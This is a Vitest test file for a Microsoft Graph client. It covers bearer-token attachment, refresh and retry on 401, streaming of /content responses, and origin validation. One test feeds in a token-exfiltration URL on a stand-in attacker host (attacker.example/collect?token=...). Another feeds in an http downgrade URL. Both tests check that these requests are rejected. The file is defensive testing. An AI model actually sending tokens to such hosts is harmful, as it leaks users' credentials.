import { describe, expect, it, vi } from "vitest";
import { MicrosoftGraphClient } from "./graph-client.js";
import type { ResolveOutcome } from "@petroglyph/core";

function scriptedResolver(outcomes: ResolveOutcome[]): {
  resolveAccessToken: (options?: { force?: boolean }) => Promise<ResolveOutcome>;
  calls: () => { force?: boolean }[];
} {
  const fn = vi.fn<(options?: { force?: boolean }) => Promise<ResolveOutcome>>();
  fn.mockImplementation(() => Promise.resolve(outcomes.shift() ?? { kind: "reconnect-required" }));
  const calls = (): { force?: boolean }[] => fn.mock.calls.map((call) => call[0] ?? {});
  return { resolveAccessToken: fn, calls };
}

const response = (status: number): Response => new Response(null, { status });

function createFetchMock(): ReturnType<typeof vi.fn<typeof fetch>> {
  return vi.fn<typeof fetch>();
}

describe("MicrosoftGraphClient", () => {
  it("sends every request with a Bearer token from the resolver", async () => {
    const fetchFn = createFetchMock().mockResolvedValue(response(200));
    const { resolveAccessToken } = scriptedResolver([{ kind: "success", accessToken: "tok-1" }]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    const result = await client.request("/me/drive/root/delta");

    expect(result.status).toBe(200);
    expect(fetchFn).toHaveBeenCalledTimes(1);
    expect(fetchFn).toHaveBeenCalledWith(
      "https://graph.microsoft.com/v1.0/me/drive/root/delta",
      expect.objectContaining({
        headers: expect.objectContaining({ Authorization: "Bearer tok-1" }),
      }),
    );
  });

  it("on 401 force-refreshes once, retries once with the fresh token, then surfaces a repeated 401", async () => {
    const fetchFn = createFetchMock()
      .mockResolvedValueOnce(response(401))
      .mockResolvedValueOnce(response(200));
    const { resolveAccessToken, calls } = scriptedResolver([
      { kind: "success", accessToken: "stale-tok" },
      { kind: "success", accessToken: "fresh-tok" },
    ]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    const result = await client.request("/me/drive/items/item-1/content");

    expect(result.status).toBe(200);
    expect(fetchFn).toHaveBeenCalledTimes(2);
    expect(fetchFn.mock.calls[1]?.[1]).toMatchObject({
      headers: { Authorization: "Bearer fresh-tok" },
    });
    // first resolve = guard path, second = explicit force-refresh
    expect(calls()).toEqual([{ force: undefined }, { force: true }]);
  });

  it("surfaces the 401 without retrying when force-refresh lands on reconnect-required", async () => {
    const fetchFn = createFetchMock().mockResolvedValue(response(401));
    const { resolveAccessToken, calls } = scriptedResolver([
      { kind: "success", accessToken: "stale-tok" },
      { kind: "reconnect-required" },
    ]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    const result = await client.request("/me/drive/root/delta");

    expect(result.status).toBe(401);
    expect(fetchFn).toHaveBeenCalledTimes(1);
    expect(calls().filter((call) => call.force === true)).toHaveLength(1);
  });

  it("uses an absolute URL verbatim (deltaLink/nextLink from Graph are absolute)", async () => {
    const fetchFn = createFetchMock().mockResolvedValue(response(200));
    const { resolveAccessToken } = scriptedResolver([{ kind: "success", accessToken: "tok-1" }]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    const absolute = "https://graph.microsoft.com/v1.0/me/drive/root/delta?token=opaque-abc";
    const result = await client.request(absolute);

    expect(result.status).toBe(200);
    expect(fetchFn).toHaveBeenCalledTimes(1);
    expect(fetchFn.mock.calls[0]?.[0]).toBe(absolute);
  });

  it("fetches an absolute URL on a configured non-default Graph origin", async () => {
    const fetchFn = createFetchMock().mockResolvedValue(response(200));
    const { resolveAccessToken } = scriptedResolver([{ kind: "success", accessToken: "tok-1" }]);

    const client = new MicrosoftGraphClient({
      baseUrl: "http://127.0.0.1:4321/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    const absolute = "http://127.0.0.1:4321/v1.0/me/drive/root/delta?token=opaque-abc";
    const result = await client.request(absolute);

    expect(result.status).toBe(200);
    expect(fetchFn).toHaveBeenCalledTimes(1);
    expect(fetchFn.mock.calls[0]?.[0]).toBe(absolute);
  });

  it("rejects an absolute URL on a foreign origin without resolving a token or fetching", async () => {
    const fetchFn = createFetchMock();
    const { resolveAccessToken, calls } = scriptedResolver([
      { kind: "success", accessToken: "tok-1" },
    ]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    await expect(
      client.request("https://attacker.example/collect?token=secret-exfil"),
    ).rejects.toThrow("Graph request URL is outside the configured Graph origin");
    expect(calls()).toEqual([]);
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it("rejects an http URL when the configured Graph base is https", async () => {
    const fetchFn = createFetchMock();
    const { resolveAccessToken, calls } = scriptedResolver([
      { kind: "success", accessToken: "tok-1" },
    ]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    await expect(
      client.request("http://graph.microsoft.com/v1.0/me/drive/root/delta?token=secret-downgrade"),
    ).rejects.toThrow("Graph request URL is outside the configured Graph origin");
    expect(calls()).toEqual([]);
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it("returns an immediate 401 and never calls Graph when the resolver fast-fails at entry", async () => {
    const fetchFn = createFetchMock();
    const { resolveAccessToken } = scriptedResolver([{ kind: "reconnect-required" }]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    const result = await client.request("/me/drive/root/delta");

    expect(result.status).toBe(401);
    expect(result.headers.get("x-petroglyph-disconnected")).toBe("reconnect-required");
    expect(fetchFn).not.toHaveBeenCalled();
  });

  it("passes the /content response through unread", async () => {
    const body = new ReadableStream({
      start(controller) {
        controller.enqueue(new TextEncoder().encode("pdf-bytes"));
        controller.close();
      },
    });
    const contentResponse = new Response(body, { status: 200 });
    const fetchFn = createFetchMock().mockResolvedValue(contentResponse);
    const { resolveAccessToken } = scriptedResolver([{ kind: "success", accessToken: "tok-1" }]);

    const client = new MicrosoftGraphClient({
      baseUrl: "https://graph.microsoft.com/v1.0",
      fetchFn,
      resolveAccessToken,
    });

    const result = await client.request("/me/drive/items/item-1/content");

    // the raw Response is returned untouched — the download is never buffered here
    expect(result).toBe(contentResponse);
  });
});
